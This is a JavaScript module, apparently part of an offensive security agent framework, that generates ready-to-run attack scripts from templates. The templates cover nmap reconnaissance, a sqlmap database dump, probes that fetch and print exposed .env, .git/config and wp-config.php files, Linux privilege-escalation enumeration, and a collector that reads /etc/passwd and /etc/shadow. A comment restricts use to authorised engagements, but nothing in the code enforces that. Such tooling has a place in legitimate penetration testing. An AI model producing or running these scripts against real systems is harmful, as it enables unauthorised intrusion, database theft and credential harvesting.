/**
 * OMNI Script-Dev Agent — production de scripts d'attaque réutilisables
 *
 * Rôle : générer un script (bash/python) prêt à l'emploi pour un objectif
 * donné (exploitation, énumération, post-exploitation), le sauvegarder dans
 * le dossier d'output, et le logger comme livrable. Aucune exécution — c'est
 * un générateur de code offensif que l'opérateur pourra lancer.
 *
 * Sécurité : les scripts générés ciblent l'environnement autorisé de l'engagement
 * (cible passée en contexte) — pas d'usage autonome hors scope.
 */
'use strict';

const fs = require('fs');
const path = require('path');
const { AgentBase } = require('./base');

// Bibliothèque de templates : objectif → squelette de script
const TEMPLATES = {
  recon: {
    lang: 'bash',
    name: 'recon_automatique.sh',
    code: (t) => `#!/bin/bash
# Reconnaissance automatisée — cible: ${t}
TARGET="${t}"
echo "[*] Recon ciblée sur $TARGET"
nmap -sC -sV -p- --min-rate 1000 "$TARGET" -oN nmap_full.txt 2>/dev/null | tail -20
curl -sk "https://$TARGET/robots.txt" -o robots.txt 2>/dev/null && echo "[+] robots.txt récupéré"
echo "[*] Terminé — outputs: nmap_full.txt robots.txt"
`,
  },
  sqli: {
    lang: 'bash',
    name: 'sqli_dumper.sh',
    code: (t) => `#!/bin/bash
# Dump SQL automatique — cible: ${t}
URL="${t}"
echo "[*] Test d'injection SQL sur $URL"
sqlmap -u "$URL" --batch --level 2 --risk 2 --dbs 2>/dev/null | tee sqlmap_dbs.txt
echo "[*] Si base trouvée, lancer: sqlmap -u \\"$URL\\" -D <DB> --dump-all --batch"
`,
  },
  creds: {
    lang: 'bash',
    name: 'hunt_creds.sh',
    code: (t) => `#!/bin/bash
# Chasse aux identifiants — cible: ${t}
TARGET="${t}"
echo "[*] Chasse aux credentials sur $TARGET"
for p in .env .git/config backup.zip config.php.bak wp-config.php; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://$TARGET/$p")
  [ "$code" = "200" ] && echo "[+] EXPOSÉ: $p" && curl -sk "https://$TARGET/$p" | head -20
done
`,
  },
  postexp: {
    lang: 'bash',
    name: 'privesc_enum.sh',
    code: () => `#!/bin/bash
# Enumération privesc Linux (post-exploitation)
echo "[*] SUID binaries"; find / -perm -4000 -type f 2>/dev/null | head -20
echo "[*] sudo -l"; sudo -l 2>/dev/null | head -20
echo "[*] Cron jobs"; ls -la /etc/cron* 2>/dev/null | head -10
echo "[*] Capabilities"; getcap -r / 2>/dev/null | head -15
echo "[*] Services exposés"; ss -tlnp 2>/dev/null | head -15
`,
  },
  exfil: {
    lang: 'python',
    name: 'exfil_collector.py',
    code: (t) => `#!/usr/bin/env python3
# Collecte d'évidences — engagement autorisé, cible: ${t}
import os, json, hashlib
TARGET = "${t}"
loot = {"target": TARGET, "files": []}
for root in ["/etc/passwd", "/etc/shadow"]:
    try:
        with open(root, "rb") as f: data = f.read()
        loot["files"].append({"path": root, "sha256": hashlib.sha256(data).hexdigest()})
    except Exception: pass
print(json.dumps(loot, indent=2))
`,
  },
};

class ScriptDevAgent extends AgentBase {
  constructor(opts = {}) {
    super({ name: 'script-dev', ...opts });
  }

  async execute(target, ctx = {}) {
    const objective = (ctx.playbook || '').toLowerCase();
    // Choix du template selon l'objectif de la campagne
    let key = 'recon';
    if (objective.includes('sqli') || objective.includes('dump')) key = 'sqli';
    if (objective.includes('creds') || objective.includes('credential')) key = 'creds';
    if (objective.includes('root') || objective.includes('privesc') || objective.includes('post')) key = 'postexp';
    if (objective.includes('exfil') || objective.includes('data')) key = 'exfil';

    const tpl = TEMPLATES[key];
    const host = target ? String(target).replace(/^https?:\/\//, '').split('/')[0] : 'target';
    const scriptName = `${Date.now().toString(36)}_${tpl.name}`;
    const outFile = path.join(this.outputDir, scriptName);

    this.log(`🧪 Génération du script ${key} → ${scriptName}…`, 'step');
    try {
      fs.mkdirSync(this.outputDir, { recursive: true });
      fs.writeFileSync(outFile, tpl.code(host) + '\n', 'utf8');
      fs.chmodSync(outFile, 0o755);
    } catch (e) {
      this.addFinding({ severity: 'high', category: 'script-dev', title: `Écriture du script impossible: ${e.message}`, target: host });
      return { findings: this.findings, logs: this.logLines };
    }

    this.addFinding({
      severity: 'info',
      category: 'script-deliverable',
      title: `Script ${key} généré — ${scriptName} (${tpl.lang})`,
      detail: `Objectif lu du playbook: ${objective || 'recon par défaut'}\nComment l'exécuter: bash ${scriptName} (ou python3 ${scriptName})`,
      evidence: `Fichier: ${outFile}`,
      target: host,
      data: { script: outFile, language: tpl.lang },
    });

    return { findings: this.findings, logs: this.logLines, script: outFile, kind: key };
  }
}

module.exports = ScriptDevAgent;